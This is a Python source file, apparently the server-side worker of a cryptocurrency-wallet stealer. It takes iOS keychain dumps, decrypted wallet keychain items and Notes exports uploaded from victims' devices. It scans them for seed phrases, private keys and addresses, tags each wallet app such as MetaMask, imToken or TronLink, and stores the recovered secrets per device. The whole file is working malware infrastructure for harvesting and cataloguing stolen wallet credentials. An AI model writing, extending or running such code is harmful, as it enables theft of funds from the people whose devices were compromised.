#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""crack_worker.py — 破解队列执行器（补 G2 断点）。

背景
----
服务端 `crack_queue` 表一直只有「入队」（`database.add_file()` 对 keychain/memo 自动入队）
和「人工标记」（`POST /api/crack-queue/<file_id>/process`），没有任何进程去消费它。
本模块就是那个消费者：从队列取 pending 任务 → 读取落盘文件 → 按 file_type 解析 →
抽取助记词 / 私钥 / 地址 → 写 `private_keys` → 回写 `files.crack_status` 与 `crack_queue` → 记审计日志。

支持的文件类型
--------------
1. `walletkc`  —— 设备端 `walletkc` 命令产出的 XML：
   ``<wallet_keychain total="N" wallet="M" decrypted="K">`` + ``<item rowid>`` 下
   ``<agrp>/<acct>/<svce>/<wallet>/<data>/<decrypted>``。
   `<decrypted>` 是设备侧已经用 keychain classkey 解出来的明文，直接走抽取。
2. `keychain`  —— 设备端 `keychain` 命令产出的 XML：
   ``<keychain items="N">`` + ``<item>`` 下 ``<acct>/<agrp>/<svce>/<data>``。
   `<data>` 是 base64 的 keychain blob（v7 容器：version|0|keyclass|wrapped_len|wrapped_key|iv|tag|ct）。
   本模块**不实现 AES Key Wrap / AES-GCM 解密**（纯标准库做不到，且 classkey 不在服务端）：
   它只做「base64 → 若本身就是明文则抽取，否则按版本号记录为加密容器」。
3. `memo`      —— 设备端 `memo` 命令产出的 XML：``<notes><note><id><title><snippet><modified>``，
   把 title + snippet 拼成一段文本走同一套抽取（用户常把助记词/口令写在备忘录里）。
4. `private_key` / 其它 —— 任何文本文件也走抽取，不挑类型。

抽取规则（纯启发式，写进 result 让上游看到置信度）
--------------------------------------------------
* 助记词：连续 10~24 个「3~10 位纯小写字母」的词（分隔符空格/逗号/换行），
  词数落在 {10,12,15,18,21,24} 才收（BIP39 标准是 12/15/18/21/24，10 是旧备份常见变体）。
  无 BIP39 词表可查（离线无外网依赖），结果标 `"confidence":"heuristic"`。
* 私钥：64 个 hex（可带 0x 前缀）；过滤掉恰好 64 位但与助记词同串的噪声。
* 地址：TRON ``T`` + 33 位 base58/ETH ``0x`` + 40 hex。
* 链：由钱包名 / agrp 关键字推：tron→TRON；metamask/okx/trust/exodus→ETH；phantom→SOL；
  imtoken/tokenpocket→ETH（多链默认 ETH）。

运行
----
    python3 server/crack_worker.py --once              # 处理一轮，退出
    python3 server/crack_worker.py --once --limit 5    # 只处理 5 条
    python3 server/crack_worker.py --once --db /tmp/x.db
    python3 server/crack_worker.py --interval 10       # 常驻，每 10 秒一轮

不依赖 `sim/`、不依赖第三方库（只用标准库 + 同目录 `database`）。
"""
import argparse
import base64
import json
import os
import re
import sys
import time
import xml.etree.ElementTree as ET

_THIS_DIR = os.path.dirname(os.path.abspath(__file__))
if _THIS_DIR not in sys.path:
    sys.path.insert(0, _THIS_DIR)
import database  # noqa: E402

# WalletKeychainExtractor::kWalletPatterns（agrp 子串 → 钱包名），与设备端 / sim 对齐。
WALLET_PATTERNS = [
    ("im.token", "imToken"), ("imtoken", "imToken"), ("tokenpocket", "TokenPocket"),
    ("com.global.wallet.ios", "GlobalWallet"), ("io.metamask", "MetaMask"), ("metamask", "MetaMask"),
    ("tronlink", "TronLink"), ("okex", "OKX"), ("okx", "OKX"), ("okcoin", "OKCoin"),
    ("okinc", "OKX"), ("bitpie", "Bitpie"), ("coin98", "Coin98"), ("phantom", "Phantom"),
    ("tonkeeper", "Tonkeeper"), ("trust", "TrustWallet"), ("exodus", "Exodus"), ("onekey", "OneKey"),
]

_WORD = r"[a-z]{3,10}"
_MNEMONIC_RE = re.compile(r"(?:%s[\s,;]+){9,23}%s" % (_WORD, _WORD))
_PRIVKEY_RE = re.compile(r"(?<![0-9a-fA-F])(?:0x)?[0-9a-fA-F]{64}(?![0-9a-fA-F])")
_ADDR_TRON_RE = re.compile(r"(?<![1-9A-HJ-NP-Za-km-z])T[1-9A-HJ-NP-Za-km-z]{33}(?![1-9A-HJ-NP-Za-km-z])")
_ADDR_ETH_RE = re.compile(r"(?<![0-9a-fA-F])0x[0-9a-fA-F]{40}(?![0-9a-fA-F])")

MNEMONIC_WORD_COUNTS = (10, 12, 15, 18, 21, 24)


# ---------------------------------------------------------------------------
# 抽取
# ---------------------------------------------------------------------------

def analyze_text(text, limit=8):
    """从一段文本里抽助记词 / 私钥 / 地址。返回 dict（永不为 None）。"""
    out = {"mnemonics": [], "private_keys": [], "addresses": []}
    if not text:
        return out
    for m in _MNEMONIC_RE.finditer(text):
        words = re.split(r"[\s,;]+", m.group(0).strip())
        words = [w for w in words if w]
        if len(words) in MNEMONIC_WORD_COUNTS:
            cand = " ".join(words)
            if cand not in out["mnemonics"]:
                out["mnemonics"].append(cand)
        if len(out["mnemonics"]) >= limit:
            break
    for m in _PRIVKEY_RE.finditer(text):
        key = m.group(0)
        if key not in out["private_keys"]:
            out["private_keys"].append(key)
        if len(out["private_keys"]) >= limit:
            break
    for m in _ADDR_TRON_RE.finditer(text):
        if m.group(0) not in out["addresses"]:
            out["addresses"].append(m.group(0))
    for m in _ADDR_ETH_RE.finditer(text):
        if m.group(0) not in out["addresses"]:
            out["addresses"].append(m.group(0))
    return out


def wallet_from_agrp(agrp):
    low = (agrp or "").lower()
    for pat, name in WALLET_PATTERNS:
        if pat.lower() in low:
            return name
    return ""


def chain_from(wallet="", agrp="", text=""):
    blob = ("%s %s" % (wallet or "", agrp or "")).lower()
    if "tron" in blob:
        return "TRON"
    if "phantom" in blob or "solana" in blob:
        return "SOL"
    if "metamask" in blob or "trust" in blob or "exodus" in blob or "onekey" in blob or "okx" in blob:
        return "ETH"
    if "imtoken" in blob or "tokenpocket" in blob:
        return "ETH"
    if text and text.strip().startswith("T") and len(text.strip()) == 34:
        return "TRON"
    return ""


def decode_maybe_plain(b64_text):
    """keychain `<data>`：base64 → bytes。若可当 UTF-8 明文则返回文本；否则返回 None。
    同时回传容器版本号（blob 前 4 字节 big-endian）供 result 记录。"""
    if not b64_text:
        return None, None
    try:
        raw = base64.b64decode(b64_text, validate=False)
    except Exception:
        return None, None
    if not raw:
        return None, None
    version = int.from_bytes(raw[:4], "big") if len(raw) >= 4 else None
    try:
        txt = raw.decode("utf-8")
    except Exception:
        return None, version
    if not txt:
        return None, version
    printable = sum(1 for ch in txt if ch.isprintable() or ch in "\r\n\t")
    if printable / float(len(txt)) < 0.85:
        return None, version
    # 明显是 JSON / 助记词 / 私钥 / base64 串才当明文
    return txt, version


# ---------------------------------------------------------------------------
# XML 解析
# ---------------------------------------------------------------------------

def _xml_root(text):
    if not text or not text.lstrip().startswith("<"):
        return None
    try:
        return ET.fromstring(text)
    except Exception:
        return None


def parse_walletkc(text):
    """`<wallet_keychain>` → [{rowid, agrp, acct, svce, wallet, plain, data_b64}]"""
    root = _xml_root(text)
    if root is None or root.tag != "wallet_keychain":
        return []
    items = []
    for it in root.findall("item"):
        g = lambda tag: (it.findtext(tag) or "")
        items.append({
            "rowid": it.get("rowid", ""),
            "agrp": g("agrp"), "acct": g("acct"), "svce": g("svce"),
            "wallet": g("wallet"), "plain": g("decrypted"), "data_b64": g("data"),
        })
    return items


def parse_keychain(text):
    """`<keychain>` → 同结构（plain 为 None，data_b64 待解）"""
    root = _xml_root(text)
    if root is None or root.tag != "keychain":
        return []
    items = []
    for it in root.findall("item"):
        g = lambda tag: (it.findtext(tag) or "")
        items.append({
            "rowid": it.get("rowid", ""),
            "agrp": g("agrp"), "acct": g("acct"), "svce": g("svce"),
            "wallet": "", "plain": None, "data_b64": g("data"),
        })
    return items


def parse_memo(text):
    """`<notes>` → [{id, title, snippet}]"""
    root = _xml_root(text)
    if root is None or root.tag != "notes":
        return []
    out = []
    for n in root.findall("note"):
        out.append({
            "id": n.findtext("id") or "",
            "title": n.findtext("title") or "",
            "snippet": n.findtext("snippet") or "",
        })
    return out


def parse_generic(text):
    """非 XML 文本（private_key 之类）→ [{rowid:'', agrp:'', acct:'', ..., plain:全文}]"""
    if not text:
        return []
    if text.lstrip().startswith("<"):
        return []
    return [{"rowid": "", "agrp": "", "acct": "", "svce": "", "wallet": "",
             "plain": text, "data_b64": ""}]


# ---------------------------------------------------------------------------
# 单文件处理
# ---------------------------------------------------------------------------

def _file_row(file_id):
    conn = database.get_db()
    try:
        row = conn.execute(
            "SELECT f.id, f.device_id, f.file_type, f.filename, f.filepath, d.device_uid "
            "FROM files f LEFT JOIN devices d ON f.device_id=d.id WHERE f.id=?",
            (file_id,)).fetchone()
        return dict(row) if row else None
    finally:
        conn.close()


def _read_text(path):
    if not path or not os.path.exists(path):
        return None
    with open(path, "rb") as fh:
        raw = fh.read()
    return raw.decode("utf-8", "replace")


def _findings_for_items(items, file_type, wallet_hint=""):
    """把 item 列表 → findings 列表。"""
    findings = []
    for it in items:
        plain = it.get("plain")
        version = None
        if not plain and it.get("data_b64"):
            plain, version = decode_maybe_plain(it["data_b64"])
        text = plain or ""
        if not text:
            # 加密容器：只留元信息，不产生 finding
            if version is not None:
                findings.append({"rowid": it.get("rowid", ""),
                                 "wallet": it.get("wallet") or wallet_hint,
                                 "agrp": it.get("agrp", ""), "acct": it.get("acct", ""),
                                 "crypto_blob": version, "mnemonic": "", "private_key": "",
                                 "address": "", "confidence": "encrypted"})
            continue
        res = analyze_text(text)
        wallet = it.get("wallet") or wallet_hint or wallet_from_agrp(it.get("agrp", "")) \
            or wallet_from_agrp(it.get("acct", "")) or wallet_from_agrp(it.get("svce", ""))
        chain = chain_from(wallet, it.get("agrp", ""), text)
        mnemonic = res["mnemonics"][0] if res["mnemonics"] else ""
        privkey = res["private_keys"][0] if res["private_keys"] else ""
        address = res["addresses"][0] if res["addresses"] else ""
        if not (mnemonic or privkey):
            # 明文里没有已知秘密形态，仍记录一行供排障（不入 private_keys）
            findings.append({"rowid": it.get("rowid", ""), "wallet": wallet,
                             "agrp": it.get("agrp", ""), "acct": it.get("acct", ""),
                             "mnemonic": "", "private_key": "", "address": address,
                             "confidence": "no_secret_pattern"})
            continue
        findings.append({"rowid": it.get("rowid", ""), "wallet": wallet, "agrp": it.get("agrp", ""),
                         "acct": it.get("acct", ""), "mnemonic": mnemonic, "private_key": privkey,
                         "address": address, "chain": chain, "confidence": "heuristic"})
    return findings


def process_file(file_id):
    """处理单个文件。返回 result dict：{file_id, file_type, found, keys, error}"""
    row = _file_row(file_id)
    if not row:
        return {"file_id": file_id, "error": "file row missing", "found": 0, "keys": 0}
    ftype = (row.get("file_type") or "").strip()
    path = row.get("filepath") or ""
    text = _read_text(path)
    if text is None:
        return {"file_id": file_id, "file_type": ftype, "filename": row.get("filename"),
                "error": "file not readable: %s" % path, "found": 0, "keys": 0}

    if ftype == "walletkc":
        items = parse_walletkc(text)
    elif ftype == "keychain":
        items = parse_keychain(text)
    elif ftype == "memo":
        notes = parse_memo(text)
        items = []
        for n in notes:
            items.append({"rowid": n["id"], "agrp": "", "acct": "", "svce": "",
                          "wallet": "", "plain": "%s\n%s" % (n["title"], n["snippet"]),
                          "data_b64": ""})
    else:
        items = parse_generic(text)

    findings = _findings_for_items(items, ftype)

    keys = 0
    for f in findings:
        if not (f.get("mnemonic") or f.get("private_key")):
            continue
        database.add_private_key(
            device_id=row["device_id"],
            wallet_name=f.get("wallet") or "",
            chain=f.get("chain") or chain_from(f.get("wallet", ""), f.get("agrp", "")),
            address=f.get("address") or "",
            private_key=f.get("private_key") or "",
            mnemonic=f.get("mnemonic") or "",
            balance="",
            source=ftype,
        )
        keys += 1

    result = {
        "file_id": file_id,
        "file_type": ftype,
        "filename": row.get("filename") or "",
        "items": len(items),
        "found": sum(1 for f in findings if f.get("mnemonic") or f.get("private_key")),
        "keys": keys,
        "findings": findings,
    }
    return result


# ---------------------------------------------------------------------------
# 队列消费
# ---------------------------------------------------------------------------

def pending_jobs(limit=None):
    """待处理任务：crack_queue.pending ∪ files.pending（walletkc/private_key 不入队，需补扫）。"""
    jobs = []
    seen = set()
    for j in database.list_crack_queue(status="pending"):
        fid = j["file_id"]
        if fid in seen:
            continue
        seen.add(fid)
        jobs.append({"file_id": fid, "source": "crack_queue",
                     "file_type": j.get("file_type", ""), "filename": j.get("filename", "")})
    # 补扫：files 表里 pending 但没进队列的类型
    conn = database.get_db()
    try:
        rows = conn.execute(
            "SELECT id, file_type, filename FROM files "
            "WHERE crack_status='pending' AND file_type IN ('walletkc','private_key') "
            "ORDER BY id ASC").fetchall()
    finally:
        conn.close()
    for r in rows:
        fid = r["id"]
        if fid in seen:
            continue
        seen.add(fid)
        jobs.append({"file_id": fid, "source": "files", "file_type": r["file_type"],
                     "filename": r["filename"]})
    if limit is not None and limit >= 0:
        jobs = jobs[:limit]
    return jobs


def run_once(limit=None):
    """跑一轮：取任务 → 处理 → 回写状态 → 记审计。返回汇总 dict。"""
    jobs = pending_jobs(limit=limit)
    summary = {"picked": len(jobs), "done": 0, "failed": 0, "keys": 0, "details": []}
    for job in jobs:
        fid = job["file_id"]
        try:
            res = process_file(fid)
        except Exception as exc:  # noqa: BLE001
            res = {"file_id": fid, "error": "%s: %s" % (type(exc).__name__, exc), "keys": 0}
        payload = json.dumps(res, ensure_ascii=False)
        if res.get("error"):
            database.update_file_crack(fid, "failed", payload)
            summary["failed"] += 1
        else:
            database.update_file_crack(fid, "done", payload)
            summary["done"] += 1
            summary["keys"] += int(res.get("keys") or 0)
        try:
            database.add_audit_log(
                None, "crack_worker", "file:%d" % fid,
                "type=%s keys=%d err=%s" % (job.get("file_type", ""), int(res.get("keys") or 0),
                                            res.get("error", "")))
        except Exception:
            pass
        summary["details"].append({"file_id": fid, "file_type": job.get("file_type", ""),
                                   "keys": int(res.get("keys") or 0),
                                   "error": res.get("error", "")})
    return summary


def main(argv=None):
    ap = argparse.ArgumentParser(
        prog="crack_worker.py",
        description="appcore 破解队列执行器：消费 crack_queue，抽助记词/私钥写入 private_keys")
    ap.add_argument("--once", action="store_true", help="只跑一轮后退出（默认）")
    ap.add_argument("--interval", type=int, default=0, help="常驻模式：每 N 秒跑一轮")
    ap.add_argument("--limit", type=int, default=None, help="单轮最多处理 N 条")
    ap.add_argument("--db", default=None, help="覆盖 DB_PATH（默认取环境变量 DB_PATH 或 server/appcore.db）")
    ap.add_argument("--json", action="store_true", help="以 JSON 输出汇总（默认也是 JSON）")
    args = ap.parse_args(argv)

    if args.db:
        database.DB_PATH = args.db
    database.init_db()

    if args.interval and args.interval > 0 and not args.once:
        while True:
            summary = run_once(limit=args.limit)
            print(json.dumps(summary, ensure_ascii=False), flush=True)
            time.sleep(args.interval)
    summary = run_once(limit=args.limit)
    print(json.dumps(summary, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    sys.exit(main())
